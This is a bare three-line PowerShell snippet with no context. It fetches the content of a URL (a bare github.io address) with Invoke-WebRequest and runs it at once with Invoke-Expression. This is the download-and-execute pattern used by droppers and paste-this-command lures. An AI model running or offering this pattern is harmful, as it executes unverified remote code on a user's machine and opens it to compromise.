
$Url = "https://github.io"
$Content = (Invoke-WebRequest -Uri $Url -UseBasicParsing).Content
Invoke-Expression $Content

